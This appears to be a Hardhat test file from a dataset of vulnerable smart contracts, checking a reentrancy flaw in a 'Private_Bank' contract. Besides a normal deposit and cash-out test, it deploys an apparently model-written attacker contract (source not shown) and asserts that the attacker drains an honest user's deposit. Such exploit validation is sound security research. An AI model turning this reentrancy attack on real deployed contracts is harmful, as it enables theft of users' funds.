const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("Private_Bank reentrancy", function () {
  const base = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/reentrancy/0xb5e1b1ee15c6fa0e48fce100125569d430f1bd12.sol"
  );

  function loadFactory(name) {
    const json = JSON.parse(fs.readFileSync(path.join(base, name + ".json")));
    return ethers.getContractFactory(json.abi, json.bytecode);
  }

  async function deployBank() {
    const Log = await loadFactory("Log");
    const log = await Log.deploy();
    await log.waitForDeployment();

    const Bank = await loadFactory("Private_Bank");
    const bank = await Bank.deploy(await log.getAddress());
    await bank.waitForDeployment();
    return bank;
  }

  it("functional check", async function () {
    const [user] = await ethers.getSigners();
    const bank = await deployBank();

    const depositAmount = ethers.parseEther("2");
    await (await bank.connect(user).Deposit({ value: depositAmount })).wait();

    expect(await bank.balances(user.address)).to.equal(depositAmount);

    const before = await ethers.provider.getBalance(await bank.getAddress());
    expect(before).to.equal(depositAmount);

    await (await bank.connect(user).CashOut(depositAmount)).wait();

    expect(await bank.balances(user.address)).to.equal(0n);
    expect(await ethers.provider.getBalance(await bank.getAddress())).to.equal(0n);
  });

  it("exploit", async function () {
    const [deployer, honest, attackerOwner] = await ethers.getSigners();
    const bank = await deployBank();

    // Honest user funds the bank.
    await (await bank.connect(honest).Deposit({ value: ethers.parseEther("5") })).wait();

    const AttackFactory = await ethers.getContractFactory(
      "contracts/llm/0xb5e1b1ee15c6fa0e48fce100125569d430f1bd12_attack.sol:Attacker"
    );
    const attacker = await AttackFactory.connect(attackerOwner).deploy(await bank.getAddress());
    await attacker.waitForDeployment();

    const stake = ethers.parseEther("2");
    await (await attacker.connect(attackerOwner).attack({ value: stake })).wait();

    const drained = await ethers.provider.getBalance(await attacker.getAddress());

    // Attacker drained more than its own stake (stole other users' funds).
    expect(drained).to.be.gt(stake);
    // Bank effectively emptied of the honest user's funds.
    const bankBal = await ethers.provider.getBalance(await bank.getAddress());
    expect(bankBal).to.be.lt(ethers.parseEther("5"));
  });
});
